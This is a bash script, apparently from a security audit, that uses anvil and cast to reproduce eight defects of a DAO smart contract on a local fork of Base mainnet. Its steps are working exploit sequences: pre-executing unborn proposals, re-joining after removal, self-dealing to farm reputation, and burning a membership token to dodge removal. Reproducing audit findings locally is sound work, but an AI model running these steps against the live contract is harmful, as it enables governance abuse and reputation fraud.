#!/usr/bin/env bash
# Reproduces the defects D1-D8 of the version-1 PnR DAO contract on a LOCAL fork of
# Base mainnet; nothing is sent to the real chain. Usage:
#   anvil --fork-url https://mainnet.base.org --fork-block-number 64633276 --port 8546
#   bash fork_checks.sh
# Reproduces contract behaviours on a LOCAL fork of Base mainnet (nothing is sent to the real chain).
set -u
R=http://127.0.0.1:8546
D=0x7f09e59FEd0d80be8A093065C60A98B5C6BFd2dD
OWN=0xae8f25fc3c3cA9dcF2d87bd7C1d732420e2DF835
M1=0x1c7433A4A78e1C5748d01D9429F7b39e9eaDBdd4
M2=0x49232fAb34a0448aC710C5FE90C59bDB4Efb00f2
OUT=0x000000000000000000000000000000000000dEaD
for a in $OWN $M1 $M2 $OUT; do cast rpc anvil_impersonateAccount $a --rpc-url $R >/dev/null; cast rpc anvil_setBalance $a 0x56BC75E2D63100000 --rpc-url $R >/dev/null; done
send(){ cast send --unlocked --from "$@" --rpc-url $R --json 2>&1 | python3 -c "import sys,json
t=sys.stdin.read()
try:
  j=json.loads(t); print('   status',int(j['status'],16),'gas',int(j['gasUsed'],16))
except Exception: print('   REVERT/ERR:', t.strip().splitlines()[-1][:160])"; }
info(){ cast call $D 'getMemberInfo(address)(uint256,bool,uint256,bool)' $1 --rpc-url $R | tr '\n' ' '; echo; }
warp(){ cast rpc evm_increaseTime $1 --rpc-url $R >/dev/null; cast rpc evm_mine --rpc-url $R >/dev/null; }

echo "== Check 0: execute the two June proposals (deadlines passed)"
send $OUT $D 'executeProposal(uint256)' 1
send $OUT $D 'executeProposal(uint256)' 2
echo -n "   M2 after warning (rep,active,warn,hiRiskRestricted): "; info $M2
echo -n "   M1 after restriction: "; info $M1

echo "== Check 1 (D4): a NON-member pre-executes a proposal id that does not exist yet"
send $OUT $D 'executeProposal(uint256)' 3
echo "   owner now creates REMOVE_MEMBER + IDENTITY_REVEAL proposal against M2 (gets id 3)"
send $OWN $D 'createProposal(address,string,uint8,uint8,bytes32)' $M2 "removal test" 0 3 0x0000000000000000000000000000000000000000000000000000000000000000
send $OWN $D 'vote(uint256,bool,bytes32[])' 3 true '[]'
send $M1  $D 'vote(uint256,bool,bytes32[])' 3 true '[]'
warp 700000
echo "   executing proposal 3 after the deadline:"
send $OUT $D 'executeProposal(uint256)' 3

echo "== Check 2: vote-driven removal + reveal on a fresh proposal id (4)"
send $OWN $D 'createProposal(address,string,uint8,uint8,bytes32)' $M2 "removal test 2" 0 3 0x0000000000000000000000000000000000000000000000000000000000000000
send $OWN $D 'vote(uint256,bool,bytes32[])' 4 true '[]'
send $M1  $D 'vote(uint256,bool,bytes32[])' 4 true '[]'
warp 700000
H=$(cast send --unlocked --from $OUT $D 'executeProposal(uint256)' 4 --rpc-url $R --json | python3 -c "import sys,json;print(json.load(sys.stdin)['transactionHash'])")
cast receipt $H --rpc-url $R --json | python3 -c "
import sys,json; r=json.load(sys.stdin); print('   executeProposal(4) gas', int(r['gasUsed'],16))
for l in r['logs']: print('   log topic0', l['topics'][0][:18], 'data', l['data'][:200])"
echo -n "   M2 after removal: "; info $M2
echo "   memberCount: $(cast call $D 'getMemberCount()(uint256)' --rpc-url $R)"

echo "== Check 3 (D1): the removed member re-joins from the SAME address, no new DKYC"
send $M2 $D 'joinDAO(bytes32,bytes32)' 0x1111111111111111111111111111111111111111111111111111111111111111 0x2222222222222222222222222222222222222222222222222222222222222222
echo -n "   M2 after re-join: "; info $M2
echo "   memberCount: $(cast call $D 'getMemberCount()(uint256)' --rpc-url $R)"

echo "== Check 4 (D2): self-deal (buyer == seller) and completion -> reputation farming"
echo -n "   M1 before: "; info $M1
send $M1 $D 'createPrivateDeal(address,string,uint256,uint256,bytes32)' $M1 "self" 2000000000 1 0x0000000000000000000000000000000000000000000000000000000000000000 --value 1000
DID=$(cast call $D 'getDealInfo(uint256)(address,address,uint256,uint8,uint256,uint256)' 4 --rpc-url $R | head -2 | tr '\n' ' '); echo "   deal 4 buyer/seller: $DID"
send $M1 $D 'completeDeal(uint256,bytes32[])' 4 '[]'
echo -n "   M1 after one self-deal: "; info $M1

echo "== Check 5 (D3): disputed deal 3 from June - status and contract balance (no release path exists)"
cast call $D 'getDealInfo(uint256)(address,address,uint256,uint8,uint256,uint256)' 3 --rpc-url $R | tr '\n' ' '; echo
echo "   contract balance (wei): $(cast balance $D --rpc-url $R)"

echo "== Check 6 (D5): owner reveal on an address that NEVER joined, with an arbitrary string"
H=$(cast send --unlocked --from $OWN $D 'emergencyIdentityReveal(address,string)' 0x00000000000000000000000000000000000BEEF0 "any text the owner likes" --rpc-url $R --json | python3 -c "import sys,json;print(json.load(sys.stdin)['transactionHash'])")
cast receipt $H --rpc-url $R --json | python3 -c "
import sys,json; r=json.load(sys.stdin); print('   status',int(r['status'],16),'logs',len(r['logs']))"

echo "== Check 7 (D8): a member burns its own membership token, then cannot be removed"
AUTH=0x6148F08e317Ee06a2Fac8dAc4232b6f715Df273f
TID=$(cast call $AUTH 'memberTokens(address)(uint256)' $M1 --rpc-url $R)
send $M1 $AUTH 'burn(uint256)' $TID
echo -n "   M1 after burning its token (rep,active,warn,hiRisk): "; info $M1
P=$(cast call $D 'proposals(uint256)(uint256)' 5 --rpc-url $R 2>/dev/null | head -1)
send $OWN $D 'createProposal(address,string,uint8,uint8,bytes32)' $M1 "remove M1" 0 2 0x0000000000000000000000000000000000000000000000000000000000000000
send $OWN $D 'vote(uint256,bool,bytes32[])' 5 true '[]'
send $M2 $D 'vote(uint256,bool,bytes32[])' 5 true '[]'
warp 700000
echo "   executing the removal of M1:"
send $OUT $D 'executeProposal(uint256)' 5
